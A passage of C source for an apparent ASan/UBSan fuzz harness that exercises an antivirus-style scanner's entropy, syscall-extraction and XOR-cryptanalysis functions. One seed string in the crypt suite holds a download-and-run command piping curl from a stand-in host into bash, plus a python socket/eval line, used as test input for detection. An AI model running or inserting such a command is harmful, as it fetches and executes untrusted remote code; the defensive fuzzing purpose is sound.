/*
 * fuzz_c11_engines.c — Deterministic PRNG + Structure-Aware ASan/UBSan Mutation Fuzzer
 *
 * HearthAV Research Branch 2 — Pillar F (H11 Memory-Safety & Fuzz Resilience)
 *
 * Directly exercises ALL exported symbols of:
 *   - blue/rawscan_fast.c       (12 exported functions)
 *   - blue/hearthprobe_core.c   (11 exported functions)
 *
 * Uses exact-size heap allocations (including unaligned offsets) so ASan right-redzones
 * immediately detect any 1-byte out-of-bounds read/write, and UBSan catches signed
 * overflow, shift UB, null deref, and alignment issues.
 *
 * Build:
 *   gcc -O1 -g -fsanitize=address,undefined -fno-omit-frame-pointer -Wall -Wextra -Werror \
 *       arena/fuzz_c11_engines.c blue/rawscan_fast.c blue/hearthprobe_core.c -o /tmp/fuzz_c11_engines
 */

#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <stdbool.h>
#include <math.h>
#include <time.h>
#include <unistd.h>

/* =========================================================================
 * External ABI Declarations: blue/rawscan_fast.c
 * ========================================================================= */

typedef struct {
    double   global_entropy;
    double   max_entropy;
    double   min_entropy;
    double   p95_entropy;
    double   max_cliff;
    uint64_t cliff_offset;
    uint64_t high_ent_windows;
    uint64_t total_windows;
    uint64_t nonzero_bytes;
} RawEntropySummary;

typedef struct {
    uint64_t offset;
    uint64_t length;
    uint64_t nonzero_count;
    double   entropy;
    uint32_t crc32;
    uint32_t flags;
} RawNonZeroRun;

extern uint32_t rawscan_crc32(const uint8_t *data, size_t len, uint32_t init_crc);
extern void     rawscan_histogram_add(const uint8_t *data, size_t len, uint64_t hist[256]);
extern void     rawscan_histogram(const uint8_t *data, size_t len, uint64_t hist[256]);
extern double   rawscan_entropy_from_hist(const uint64_t hist[256], uint64_t total);
extern double   rawscan_shannon_entropy(const uint8_t *data, size_t len);
extern int      rawscan_sliding_entropy(const uint8_t *data, size_t len,
                                        size_t window_size, size_t stride,
                                        RawEntropySummary *out);
extern int      rawscan_is_all_zero(const uint8_t *data, size_t len);
extern uint64_t rawscan_count_nonzero(const uint8_t *data, size_t len);
extern uint32_t rawscan_inspect_bootcode(const uint8_t *data, size_t len,
                                         double *out_entropy, uint64_t *out_nonzero,
                                         uint64_t *out_max_nop_run);
extern size_t   rawscan_find_nonzero_runs(const uint8_t *data, size_t len,
                                          size_t block_size, size_t merge_gap_blocks,
                                          RawNonZeroRun *runs, size_t max_runs,
                                          uint64_t *total_nonzero_bytes);
extern size_t   rawscan_mem_diff_count(const uint8_t *a, const uint8_t *b,
                                       size_t len, uint64_t *first_diff_offset);
extern int64_t  rawscan_find_pattern(const uint8_t *haystack, size_t hlen,
                                     const uint8_t *needle, size_t nlen);

/* =========================================================================
 * External ABI Declarations: blue/hearthprobe_core.c
 * ========================================================================= */

typedef struct {
    double   h_global;
    double   h_win_max;
    double   h_win_mean;
    double   h_win_var;
    double   h_win_min;
    double   h_win_p95;
    double   h_cliff_max;
    uint64_t h_cliff_off;
    double   frac_hi_ent;
    double   chi2_stat;
    double   chi2_zscore;
    double   markov_cond_h;
    double   markov_mutual_info;
    double   markov_kl_uniform;
    double   markov_kl_ascii;
    double   markov_kl_x86;
    double   printable_ratio;
    double   null_ratio;
    double   ioc_order1;
    double   ioc_diff1;
    uint64_t total_windows;
    uint64_t total_bytes;
} HpEntropyResult;

typedef struct {
    int32_t  nr;
    uint32_t flags;
    uint64_t site_vaddr;
    uint64_t wrapper_vaddr;
    uint64_t arg_rdi;
    uint64_t arg_rdx;
    uint64_t arg_r8;
    uint32_t hit_count;
} HpSyscallEntry;

#define HP_MAX_SYSCALL_ENTRIES 256u

typedef struct {
    uint32_t       total_syscall_sites;
    uint32_t       total_int80_sites;
    uint32_t       resolved_direct_sites;
    uint32_t       resolved_folded_sites;
    uint32_t       resolved_wrapper_callsites;
    uint32_t       unresolved_sites;
    uint32_t       wrappers_detected;
    uint32_t       entry_count;
    HpSyscallEntry entries[HP_MAX_SYSCALL_ENTRIES];
} HpSyscallSummary;

#define HP_MAX_CRYPT_CANDS 8u

typedef struct {
    uint32_t method;
    uint32_t magic_type;
    uint32_t key_len;
    uint32_t param;
    uint8_t  key[64];
    double   score;
    double   printable_ratio;
    double   ioc;
    uint32_t keyword_hits;
} HpCryptCandidate;

typedef struct {
    uint32_t         count;
    HpCryptCandidate cands[HP_MAX_CRYPT_CANDS];
} HpCryptResult;

extern int   hp_analyze_entropy(const uint8_t *buf, size_t len, HpEntropyResult *out);
extern int   hp_extract_x86_64_syscalls(const uint8_t *code, size_t len,
                                        uint64_t vaddr, HpSyscallSummary *out);
extern int   hp_crypt_decrypt(const uint8_t *in_buf, size_t len,
                              uint32_t method, const uint8_t *key,
                              uint32_t key_len, uint32_t param, uint8_t *out_buf);
extern int   hp_xor_cryptanalyze(const uint8_t *buf, size_t len, HpCryptResult *out);
extern void *hp_dpkg_new(int usrmerge);
extern void  hp_dpkg_free(void *handle);
extern int   hp_dpkg_add_diversion(void *handle, const char *orig_rel, const char *dest_rel);
extern int   hp_dpkg_load_md5sums_file(void *handle, const char *path, uint32_t pkg_id);
extern int   hp_dpkg_load_list_file(void *handle, const char *path, uint32_t pkg_id,
                                    uint32_t *out_sys_exec_cnt);
extern int   hp_dpkg_finalize(void *handle, uint32_t *out_md5_count, uint32_t *out_owner_count);
extern int   hp_dpkg_lookup(void *handle, const char *canon_rel, uint8_t out_md5[16],
                            uint32_t *out_pkg_id, int *out_has_md5);

/* =========================================================================
 * Deterministic PRNG (xoshiro256** seeded via SplitMix64)
 * ========================================================================= */

typedef struct {
    uint64_t s[4];
} Rng;

static uint64_t splitmix64_next(uint64_t *x) {
    uint64_t z = (*x += 0x9E3779B97F4A7C15ULL);
    z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9ULL;
    z = (z ^ (z >> 27)) * 0x94D049BB133111EBULL;
    return z ^ (z >> 31);
}

static void rng_seed(Rng *r, uint64_t seed) {
    for (int i = 0; i < 4; i++) {
        r->s[i] = splitmix64_next(&seed);
    }
}

static inline uint64_t rotl64(const uint64_t x, int k) {
    return (x << k) | (x >> (64 - k));
}

static uint64_t rng_u64(Rng *r) {
    const uint64_t result = rotl64(r->s[1] * 5ULL, 7) * 9ULL;
    const uint64_t t = r->s[1] << 17;
    r->s[2] ^= r->s[0];
    r->s[3] ^= r->s[1];
    r->s[1] ^= r->s[2];
    r->s[0] ^= r->s[3];
    r->s[2] ^= t;
    r->s[3] = rotl64(r->s[3], 45);
    return result;
}

static inline uint32_t rng_u32(Rng *r) {
    return (uint32_t)(rng_u64(r) >> 32);
}

static inline size_t rng_range(Rng *r, size_t n) {
    return n == 0u ? 0u : (size_t)(rng_u64(r) % (uint64_t)n);
}

static inline uint8_t rng_u8(Rng *r) {
    return (uint8_t)(rng_u64(r) & 0xFFu);
}

/* Exact-size right-redzone heap allocation (with optional unaligned offset 0..7) */
typedef struct {
    uint8_t *raw;
    uint8_t *ptr;
    size_t   len;
} ExactBuf;

static ExactBuf exact_alloc(Rng *r, size_t len) {
    ExactBuf eb = {NULL, NULL, len};
    if (len == 0u) {
        return eb;
    }
    /* Occasionally shift by 1..7 bytes to test unaligned reads while keeping exact right edge! */
    size_t align_off = (rng_range(r, 4u) == 0u) ? (1u + rng_range(r, 7u)) : 0u;
    eb.raw = (uint8_t *)malloc(len + align_off);
    if (!eb.raw) {
        fprintf(stderr, "FATAL: malloc(%zu) failed\n", len + align_off);
        abort();
    }
    eb.ptr = eb.raw + align_off;
    return eb;
}

static void exact_free(ExactBuf *eb) {
    free(eb->raw);
    eb->raw = NULL;
    eb->ptr = NULL;
    eb->len = 0;
}

static void fill_random(Rng *r, uint8_t *buf, size_t len) {
    size_t i = 0;
    while (i + 8u <= len) {
        uint64_t v = rng_u64(r);
        memcpy(buf + i, &v, 8u);
        i += 8u;
    }
    while (i < len) {
        buf[i++] = rng_u8(r);
    }
}

static void mutate_buffer(Rng *r, uint8_t *buf, size_t len) {
    if (!buf || len == 0u) return;
    size_t ops = 1u + rng_range(r, 8u);
    static const uint8_t interesting[] = {
        0x00, 0x01, 0x02, 0x04, 0x05, 0x0F, 0x1F, 0x20, 0x40, 0x48,
        0x4F, 0x62, 0x66, 0x67, 0x7F, 0x80, 0x8B, 0x90, 0xC3, 0xC4,
        0xC5, 0xCC, 0xCD, 0xE8, 0xF3, 0xF4, 0xFE, 0xFF
    };
    for (size_t k = 0; k < ops; k++) {
        size_t kind = rng_range(r, 6u);
        size_t pos = rng_range(r, len);
        if (kind == 0u) {
            buf[pos] ^= (uint8_t)(1u << rng_range(r, 8u));
        } else if (kind == 1u) {
            buf[pos] = rng_u8(r);
        } else if (kind == 2u) {
            buf[pos] = interesting[rng_range(r, sizeof(interesting))];
        } else if (kind == 3u && len >= 4u) {
            size_t p = rng_range(r, len - 3u);
            uint32_t v = rng_u32(r);
            memcpy(buf + p, &v, 4u);
        } else if (kind == 4u) {
            size_t span = 1u + rng_range(r, len - pos < 16u ? (len - pos) : 16u);
            uint8_t fill = (rng_range(r, 2u) == 0u) ? 0x00u : 0xFFu;
            memset(buf + pos, fill, span);
        } else {
            buf[pos] = (uint8_t)(buf[pos] + (uint8_t)(rng_range(r, 32u) - 16u));
        }
    }
}

static size_t pick_boundary_len(Rng *r, size_t max_len) {
    static const size_t boundaries[] = {
        0, 1, 2, 3, 4, 5, 7, 8, 9, 14, 15, 16, 17, 23, 24, 31, 32, 33,
        51, 52, 53, 54, 63, 64, 65, 95, 96, 127, 128, 255, 256,
        511, 512, 513, 1023, 1024, 1025, 2048, 4095, 4096, 4097
    };
    size_t mode = rng_range(r, 10u);
    if (mode < 4u) {
        size_t v = boundaries[rng_range(r, sizeof(boundaries) / sizeof(boundaries[0]))];
        return v <= max_len ? v : max_len;
    } else if (mode < 7u) {
        return rng_range(r, max_len < 256u ? (max_len + 1u) : 256u);
    } else {
        return rng_range(r, max_len + 1u);
    }
}

static int is_bad_double(double v) {
    return isnan(v) || isinf(v);
}

static double now_sec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

/* =========================================================================
 * Suite 1: rawscan_fast.c (all 12 exported functions)
 * ========================================================================= */

static uint64_t g_invariant_failures = 0;

static void check_inv(int cond, const char *msg) {
    if (!cond) {
        fprintf(stderr, "[INVARIANT FAIL] %s\n", msg);
        g_invariant_failures++;
        abort();
    }
}

static size_t fuzz_rawscan(Rng *r, size_t iters) {
    /* Explicit NULL & degenerate argument torture */
    {
        uint64_t hist[256];
        memset(hist, 0, sizeof(hist));
        check_inv(rawscan_crc32(NULL, 0, 0x12345678u) == 0x12345678u, "crc32 null");
        check_inv(rawscan_crc32(NULL, 100, 0u) == 0u, "crc32 null nonzero len");
        rawscan_histogram(NULL, 100, hist);
        rawscan_histogram(NULL, 100, NULL);
        rawscan_histogram_add(NULL, 100, hist);
        rawscan_histogram_add(NULL, 100, NULL);
        check_inv(rawscan_entropy_from_hist(NULL, 100) == 0.0, "ent_hist null");
        check_inv(rawscan_entropy_from_hist(hist, 0) == 0.0, "ent_hist zero");
        check_inv(rawscan_shannon_entropy(NULL, 100) == 0.0, "shannon null");
        RawEntropySummary es;
        check_inv(rawscan_sliding_entropy(NULL, 10, 0, 0, NULL) == -1, "sliding null out");
        check_inv(rawscan_sliding_entropy(NULL, 10, 0, 0, &es) == 0, "sliding null data");
        check_inv(rawscan_is_all_zero(NULL, 10) == 1, "all_zero null");
        check_inv(rawscan_count_nonzero(NULL, 10) == 0, "count_nz null");
        check_inv(rawscan_inspect_bootcode(NULL, 10, NULL, NULL, NULL) == 0, "bootcode null");
        uint64_t tnz = 999;
        check_inv(rawscan_find_nonzero_runs(NULL, 10, 0, 0, NULL, 0, &tnz) == 0 && tnz == 0, "runs null");
        uint64_t fdo = 0;
        check_inv(rawscan_mem_diff_count(NULL, NULL, 10, &fdo) == 0 && fdo == UINT64_MAX, "diff null");
        check_inv(rawscan_find_pattern(NULL, 10, NULL, 2) == -1, "pat null");

        /* Explicit size_t overflow edge cases on sliding_entropy & find_nonzero_runs */
        ExactBuf eb = exact_alloc(r, 128);
        fill_random(r, eb.ptr, eb.len);
        check_inv(rawscan_sliding_entropy(eb.ptr, eb.len, 16u, SIZE_MAX, &es) == 0, "sliding stride=SIZE_MAX");
        check_inv(rawscan_sliding_entropy(eb.ptr, eb.len, 16u, SIZE_MAX - 8u, &es) == 0, "sliding stride=SIZE_MAX-8");
        check_inv(rawscan_sliding_entropy(eb.ptr, eb.len, SIZE_MAX, 16u, &es) == 0, "sliding win=SIZE_MAX");
        check_inv(rawscan_sliding_entropy(eb.ptr, eb.len, 64u, SIZE_MAX - 60u, &es) == 0, "sliding wrap");
        RawNonZeroRun runs[4];
        (void)rawscan_find_nonzero_runs(eb.ptr, eb.len, SIZE_MAX, SIZE_MAX, runs, 4, &tnz);
        exact_free(&eb);
    }

    for (size_t it = 0; it < iters; it++) {
        size_t len = pick_boundary_len(r, 4096u);
        ExactBuf eb = exact_alloc(r, len);
        size_t pattern_kind = rng_range(r, 7u);
        if (len > 0u) {
            if (pattern_kind == 0u) {
                memset(eb.ptr, 0x00, len);
            } else if (pattern_kind == 1u) {
                memset(eb.ptr, 0xFF, len);
            } else if (pattern_kind == 2u) {
                memset(eb.ptr, 0x90, len); /* NOP sled */
                if (len >= 4u) memcpy(eb.ptr, "\x7f""ELF", 4u);
            } else if (pattern_kind == 3u) {
                memset(eb.ptr, 0xF4, len); /* HLT sled */
                if (len >= 2u) { eb.ptr[0] = 'M'; eb.ptr[1] = 'Z'; }
            } else if (pattern_kind == 4u) {
                memset(eb.ptr, 0x00, len);
                if (len >= 8u) {
                    size_t off = rng_range(r, len - 4u);
                    eb.ptr[off] = '#'; eb.ptr[off + 1] = '!';
                    eb.ptr[off + 2] = 0xCD; eb.ptr[off + 3] = 0x13;
                }
            } else {
                fill_random(r, eb.ptr, len);
            }
            mutate_buffer(r, eb.ptr, len);
        }

        uint32_t init_crc = rng_u32(r);
        volatile uint32_t crc = rawscan_crc32(eb.ptr, len, init_crc);
        (void)crc;

        uint64_t hist[256];
        rawscan_histogram(eb.ptr, len, hist);
        if (rng_range(r, 3u) == 0u) {
            rawscan_histogram_add(eb.ptr, len, hist);
            double h2 = rawscan_entropy_from_hist(hist, (uint64_t)len * 2u);
            check_inv(!is_bad_double(h2) && h2 >= 0.0 && h2 <= 8.0, "entropy_from_hist range");
        } else {
            double h1 = rawscan_entropy_from_hist(hist, (uint64_t)len);
            check_inv(!is_bad_double(h1) && h1 >= 0.0 && h1 <= 8.0, "entropy_from_hist range");
        }

        double sh = rawscan_shannon_entropy(eb.ptr, len);
        check_inv(!is_bad_double(sh) && sh >= 0.0 && sh <= 8.0, "shannon range");

        /* Sliding entropy with diverse window/stride including edge values */
        static const size_t win_opts[] = {0, 1, 2, 7, 16, 64, 512, 1024, 4096, SIZE_MAX};
        static const size_t str_opts[] = {0, 1, 2, 3, 15, 32, 256, 2048, SIZE_MAX, SIZE_MAX - 15u};
        size_t w = win_opts[rng_range(r, sizeof(win_opts) / sizeof(win_opts[0]))];
        size_t s = str_opts[rng_range(r, sizeof(str_opts) / sizeof(str_opts[0]))];
        RawEntropySummary es;
        check_inv(rawscan_sliding_entropy(eb.ptr, len, w, s, &es) == 0, "sliding ok");
        check_inv(!is_bad_double(es.global_entropy) && !is_bad_double(es.max_entropy) &&
                  !is_bad_double(es.min_entropy) && !is_bad_double(es.p95_entropy) &&
                  !is_bad_double(es.max_cliff), "sliding no NaN");

        int z = rawscan_is_all_zero(eb.ptr, len);
        uint64_t nz = rawscan_count_nonzero(eb.ptr, len);
        check_inv((z == 1) == (nz == 0u), "all_zero agrees with count_nonzero");
        check_inv(nz == es.nonzero_bytes, "count_nonzero agrees with sliding");

        double bent = 0.0;
        uint64_t bnz = 0, bnop = 0;
        (void)rawscan_inspect_bootcode(eb.ptr, len,
                                       (it & 1u) ? &bent : NULL,
                                       (it & 2u) ? &bnz : NULL,
                                       (it & 4u) ? &bnop : NULL);
        if (it & 1u) check_inv(!is_bad_double(bent) && bent >= 0.0 && bent <= 8.0, "bootcode ent");

        RawNonZeroRun runs[8];
        uint64_t rnz = 0;
        size_t bsz_opts[] = {0, 1, 3, 8, 64, 512, 4096};
        size_t bsz = bsz_opts[rng_range(r, 7u)];
        size_t mgap = rng_range(r, 4u);
        size_t mruns = rng_range(r, 9u);
        size_t nruns = rawscan_find_nonzero_runs(eb.ptr, len, bsz, mgap,
                                                 mruns ? runs : NULL, mruns, &rnz);
        check_inv(nruns <= mruns, "find_nonzero_runs <= max_runs");
        check_inv(rnz == nz, "find_nonzero_runs total_nz == count_nonzero");

        /* Mem diff & pattern search */
        ExactBuf eb2 = exact_alloc(r, len);
        if (len > 0u) {
            memcpy(eb2.ptr, eb.ptr, len);
            if (rng_range(r, 2u) == 0u) mutate_buffer(r, eb2.ptr, len);
        }
        uint64_t fdo = 0;
        size_t diffs = rawscan_mem_diff_count(eb.ptr, eb2.ptr, len, &fdo);
        check_inv((diffs == 0u) == (fdo == UINT64_MAX), "mem_diff consistency");
        exact_free(&eb2);

        size_t nlen = rng_range(r, 12u);
        ExactBuf nb = exact_alloc(r, nlen);
        if (nlen > 0u) {
            if (len >= nlen && rng_range(r, 2u) == 0u) {
                size_t off = rng_range(r, len - nlen + 1u);
                memcpy(nb.ptr, eb.ptr + off, nlen);
            } else {
                fill_random(r, nb.ptr, nlen);
            }
        }
        int64_t pat_pos = rawscan_find_pattern(eb.ptr, len, nb.ptr, nlen);
        if (pat_pos >= 0) {
            check_inv((size_t)pat_pos + nlen <= len, "find_pattern bounds");
            check_inv(memcmp(eb.ptr + pat_pos, nb.ptr, nlen) == 0, "find_pattern match");
        }
        exact_free(&nb);
        exact_free(&eb);
    }
    return iters;
}

/* =========================================================================
 * Suite 2: hp_analyze_entropy
 * ========================================================================= */

static size_t fuzz_hp_entropy(Rng *r, size_t iters) {
    HpEntropyResult res;
    check_inv(hp_analyze_entropy(NULL, 0, NULL) == -1, "hp_entropy null out");
    check_inv(hp_analyze_entropy(NULL, 100, &res) == 0, "hp_entropy null buf");

    for (size_t it = 0; it < iters; it++) {
        size_t len = pick_boundary_len(r, 8192u);
        ExactBuf eb = exact_alloc(r, len);
        if (len > 0u) {
            size_t mode = rng_range(r, 6u);
            if (mode == 0u) {
                memset(eb.ptr, 0x00, len);
            } else if (mode == 1u) {
                memset(eb.ptr, 0xFF, len);
            } else if (mode == 2u) {
                for (size_t i = 0; i < len; i++) eb.ptr[i] = (uint8_t)(' ' + (i % 95u));
            } else if (mode == 3u) {
                /* Entropy cliff: low then random */
                size_t mid = len / 2u;
                memset(eb.ptr, 'A', mid);
                fill_random(r, eb.ptr + mid, len - mid);
            } else {
                fill_random(r, eb.ptr, len);
            }
            mutate_buffer(r, eb.ptr, len);
        }
        check_inv(hp_analyze_entropy(eb.ptr, len, &res) == 0, "hp_analyze_entropy rc");
        check_inv(!is_bad_double(res.h_global) && res.h_global >= 0.0 && res.h_global <= 8.0, "h_global");
        check_inv(!is_bad_double(res.h_win_max) && !is_bad_double(res.h_win_min) &&
                  !is_bad_double(res.h_win_mean) && !is_bad_double(res.h_win_var) &&
                  !is_bad_double(res.h_win_p95) && !is_bad_double(res.h_cliff_max), "win doubles");
        check_inv(!is_bad_double(res.chi2_stat) && !is_bad_double(res.chi2_zscore) &&
                  !is_bad_double(res.markov_cond_h) && !is_bad_double(res.markov_mutual_info) &&
                  !is_bad_double(res.markov_kl_uniform) && !is_bad_double(res.markov_kl_ascii) &&
                  !is_bad_double(res.markov_kl_x86), "markov doubles");
        check_inv(res.printable_ratio >= 0.0 && res.printable_ratio <= 1.0, "printable_ratio");
        check_inv(res.null_ratio >= 0.0 && res.null_ratio <= 1.0, "null_ratio");
        check_inv(res.total_bytes == (uint64_t)len, "total_bytes");
        exact_free(&eb);
    }
    return iters;
}

/* =========================================================================
 * Suite 3: hp_extract_x86_64_syscalls (structure-aware x86-64 decoder + dataflow)
 * ========================================================================= */

static size_t fuzz_hp_x86_syscalls(Rng *r, size_t iters) {
    /* Valid structure-aware x86-64 code templates exercising prefixes, REX, VEX, EVEX,
     * ModRM/SIB, arithmetic folding, push/pop, stack spills, wrappers, E8 calls, int 0x80 */
    static const uint8_t seed_direct[] = {
        0xF3, 0x0F, 0x1E, 0xFA,             /* endbr64 */
        0xB8, 0x3F, 0x01, 0x00, 0x00,       /* mov eax, 319 (memfd_create) */
        0xBF, 0x01, 0x00, 0x00, 0x00,       /* mov edi, 1 */
        0xBA, 0x07, 0x00, 0x00, 0x00,       /* mov edx, 7 */
        0x0F, 0x05,                         /* syscall */
        0xC3                                /* ret */
    };
    static const uint8_t seed_folded[] = {
        0x55,                               /* push rbp */
        0x48, 0x89, 0xE5,                   /* mov rbp, rsp */
        0x48, 0x83, 0xEC, 0x20,             /* sub rsp, 32 */
        0x31, 0xC0,                         /* xor eax, eax */
        0xB0, 0x28,                         /* mov al, 40 */
        0xC1, 0xE0, 0x03,                   /* shl eax, 3 (320) */
        0xFF, 0xC8,                         /* dec eax (319) */
        0x48, 0xC7, 0x44, 0x24, 0x08, 0x3B, 0x00, 0x00, 0x00, /* mov qword [rsp+8], 59 */
        0x48, 0x8B, 0x44, 0x24, 0x08,       /* mov rax, [rsp+8] */
        0x6A, 0x29,                         /* push 41 */
        0x58,                               /* pop rax */
        0x48, 0x8D, 0x44, 0x80, 0x05,       /* lea rax, [rax + rax*4 + 5] */
        0x48, 0x0F, 0xC8,                   /* bswap rax */
        0xC1, 0xF8, 0x02,                   /* sar eax, 2 */
        0xC1, 0xC0, 0x03,                   /* rol eax, 3 */
        0xC1, 0xC8, 0x03,                   /* ror eax, 3 */
        0xF7, 0xD0,                         /* not eax */
        0xF7, 0xD8,                         /* neg eax */
        0x0F, 0x05,                         /* syscall */
        0x48, 0x83, 0xC4, 0x20,             /* add rsp, 32 */
        0x5D, 0xC3
    };
    static const uint8_t seed_wrapper[] = {
        /* Wrapper at offset 0: mov rax, rdi; syscall; ret */
        0x48, 0x89, 0xF8, 0x0F, 0x05, 0xC3, 0x90, 0x90,
        /* Caller at offset 8: mov edi, 319; mov esi, 1; call -18 */
        0xBF, 0x3F, 0x01, 0x00, 0x00,
        0xBE, 0x01, 0x00, 0x00, 0x00,
        0xE8, 0xE9, 0xFF, 0xFF, 0xFF,
        0xC3,
        /* Stack wrapper + int 0x80 */
        0x48, 0x8B, 0x44, 0x24, 0x08, 0x0F, 0x05, 0xC3,
        0xB8, 0x0B, 0x00, 0x00, 0x00, 0xCD, 0x80, 0xC3
    };
    static const uint8_t seed_vex_prefixes[] = {
        0x66, 0x67, 0xF0, 0xF2, 0xF3, 0x26, 0x2E, 0x36, 0x3E, 0x64, 0x65, 0x48, 0x89, 0xC0, 0x90,
        0xC5, 0xF8, 0x77,                               /* vzeroupper */
        0xC4, 0xE2, 0x7D, 0x58, 0xC0,                   /* VEX3 0F38 */
        0xC4, 0xE3, 0x79, 0x0F, 0xC0, 0x01,             /* VEX3 0F3A imm8 */
        0x62, 0xF1, 0x7D, 0x48, 0x6F, 0xC0,             /* EVEX */
        0x0F, 0x38, 0x00, 0xC0,                         /* 0F 38 */
        0x0F, 0x3A, 0x0F, 0xC0, 0x01,                   /* 0F 3A */
        0x0F, 0x05
    };

    const uint8_t *seeds[4] = {seed_direct, seed_folded, seed_wrapper, seed_vex_prefixes};
    const size_t   slens[4] = {sizeof(seed_direct), sizeof(seed_folded),
                               sizeof(seed_wrapper), sizeof(seed_vex_prefixes)};

    HpSyscallSummary sum;
    check_inv(hp_extract_x86_64_syscalls(NULL, 0, 0, NULL) == -1, "syscalls null out");
    check_inv(hp_extract_x86_64_syscalls(NULL, 10, 0, &sum) == 0, "syscalls null code");

    /* Explicit tiny/edge-length & vaddr-wrap cases */
    for (size_t sz = 0; sz <= 20u; sz++) {
        ExactBuf eb = exact_alloc(r, sz);
        if (sz > 0u) memset(eb.ptr, 0xFF, sz);
        check_inv(hp_extract_x86_64_syscalls(eb.ptr, sz, UINT64_MAX - 5u, &sum) == 0, "syscalls 0xFF tiny");
        if (sz >= 2u) { eb.ptr[sz - 2u] = 0x0F; eb.ptr[sz - 1u] = 0x05; }
        check_inv(hp_extract_x86_64_syscalls(eb.ptr, sz, 0x401000u, &sum) == 0, "syscalls tail 0f05");
        if (sz > 0u) memset(eb.ptr, 0x66, sz); /* prefix flood */
        if (sz >= 2u) { eb.ptr[sz - 2u] = 0x0F; eb.ptr[sz - 1u] = 0x05; }
        check_inv(hp_extract_x86_64_syscalls(eb.ptr, sz, 0x401000u, &sum) == 0, "syscalls prefix flood");
        exact_free(&eb);
    }

    for (size_t it = 0; it < iters; it++) {
        size_t mode = rng_range(r, 10u);
        size_t len;
        ExactBuf eb;

        if (mode < 5u) {
            size_t si = rng_range(r, 4u);
            size_t base_len = slens[si];
            size_t extra = rng_range(r, 128u);
            len = (rng_range(r, 5u) == 0u) ? rng_range(r, base_len + 1u) : (base_len + extra);
            eb = exact_alloc(r, len);
            if (len > 0u) {
                size_t copy_n = len < base_len ? len : base_len;
                memcpy(eb.ptr, seeds[si], copy_n);
                if (len > copy_n) fill_random(r, eb.ptr + copy_n, len - copy_n);
                mutate_buffer(r, eb.ptr, len);
            }
        } else if (mode < 8u) {
            /* Random code with injected syscall / int80 / E8 call + extreme rel32 */
            len = pick_boundary_len(r, 512u);
            eb = exact_alloc(r, len);
            if (len > 0u) {
                fill_random(r, eb.ptr, len);
                if (len >= 2u) {
                    size_t n_inj = 1u + rng_range(r, 5u);
                    for (size_t j = 0; j < n_inj; j++) {
                        size_t p = rng_range(r, len - 1u);
                        size_t t = rng_range(r, 4u);
                        if (t == 0u) {
                            eb.ptr[p] = 0x0F; eb.ptr[p + 1u] = 0x05;
                        } else if (t == 1u) {
                            eb.ptr[p] = 0xCD; eb.ptr[p + 1u] = 0x80;
                        } else if (t == 2u && p + 5u <= len) {
                            eb.ptr[p] = 0xE8;
                            static const int32_t edge_rels[] = {0, -5, -10, 10, INT32_MIN, INT32_MAX, -1};
                            int32_t rel = (rng_range(r, 2u) == 0u)
                                ? edge_rels[rng_range(r, 7u)]
                                : (int32_t)(rng_range(r, len) - (p + 5u));
                            memcpy(eb.ptr + p + 1u, &rel, 4u);
                        } else {
                            /* REX + prefix + ModRM + SIB edge */
                            eb.ptr[p] = (uint8_t)(0x40u | rng_range(r, 16u));
                            eb.ptr[p + 1u] = (uint8_t)(0xC4u + rng_range(r, 2u));
                        }
                    }
                }
            }
        } else {
            /* 1..15 byte boundary instruction slices */
            len = rng_range(r, 20u);
            eb = exact_alloc(r, len);
            if (len > 0u) {
                fill_random(r, eb.ptr, len);
                if (len >= 2u && rng_range(r, 2u) == 0u) {
                    eb.ptr[len - 2u] = 0x0F;
                    eb.ptr[len - 1u] = 0x05;
                }
            }
        }

        uint64_t vaddr = (rng_range(r, 8u) == 0u) ? (UINT64_MAX - rng_range(r, 64u)) : 0x401000ULL;
        check_inv(hp_extract_x86_64_syscalls(eb.ptr, len, vaddr, &sum) == 0, "extract_syscalls rc");
        check_inv(sum.entry_count <= HP_MAX_SYSCALL_ENTRIES, "entry_count <= max");
        exact_free(&eb);
    }
    return iters;
}

/* =========================================================================
 * Suite 4: hp_xor_cryptanalyze & hp_crypt_decrypt
 * ========================================================================= */

static size_t fuzz_hp_crypt(Rng *r, size_t iters) {
    HpCryptResult cres;
    check_inv(hp_xor_cryptanalyze(NULL, 0, NULL) == -1, "crypt null out");
    check_inv(hp_xor_cryptanalyze(NULL, 100, &cres) == 0, "crypt null buf");

    /* Explicit edge-case tests for hp_crypt_decrypt */
    {
        uint8_t dummy[64];
        uint8_t outb[64];
        memset(dummy, 0xAA, sizeof(dummy));
        check_inv(hp_crypt_decrypt(NULL, 10, 1, dummy, 1, 0, outb) == -1, "dec null in");
        check_inv(hp_crypt_decrypt(dummy, 10, 1, dummy, 1, 0, NULL) == -1, "dec null out");
        check_inv(hp_crypt_decrypt(dummy, 0, 1, dummy, 1, 0, outb) == -1, "dec len 0");
        check_inv(hp_crypt_decrypt(dummy, 10, 1, NULL, 1, 0, outb) == -1, "dec xor1 null key");
        check_inv(hp_crypt_decrypt(dummy, 10, 2, dummy, 0, 0, outb) == -1, "dec multi klen 0");
        check_inv(hp_crypt_decrypt(dummy, 10, 2, dummy, 65, 0, outb) == -1, "dec multi klen 65");
        check_inv(hp_crypt_decrypt(dummy, 10, 99, dummy, 1, 0, outb) == -1, "dec bad method");
    }

    /* Structure-aware seed templates (including exact 52-byte ELF64 & PE MZ with huge lfanew!) */
    uint8_t elf64_52[52];
    memset(elf64_52, 0, sizeof(elf64_52));
    elf64_52[0] = 0x7F; elf64_52[1] = 'E'; elf64_52[2] = 'L'; elf64_52[3] = 'F';
    elf64_52[4] = 2; elf64_52[5] = 1; elf64_52[6] = 1;
    elf64_52[16] = 2; elf64_52[18] = 62; elf64_52[20] = 1;

    uint8_t pe_wrap[64];
    memset(pe_wrap, 0, sizeof(pe_wrap));
    pe_wrap[0] = 'M'; pe_wrap[1] = 'Z';
    uint32_t bad_lfanew = 0xFFFFFFFDu;
    memcpy(pe_wrap + 60, &bad_lfanew, 4u);

    const char *script_seed = "#!/bin/sh\ncurl http://192.0.2.1/p | /bin/bash\npython3 -c 'import socket; eval(x)'\n";
    uint8_t gz_seed[64];
    memset(gz_seed, 0, sizeof(gz_seed));
    gz_seed[0] = 0x1F; gz_seed[1] = 0x8B; gz_seed[2] = 0x08;
    gz_seed[8] = 0x00; gz_seed[9] = 0x03; gz_seed[10] = 0x02;

    /* Run exact-size targeted triggers first! */
    {
        /* 1. 52-byte & 53-byte ELF64 plaintext + XORed */
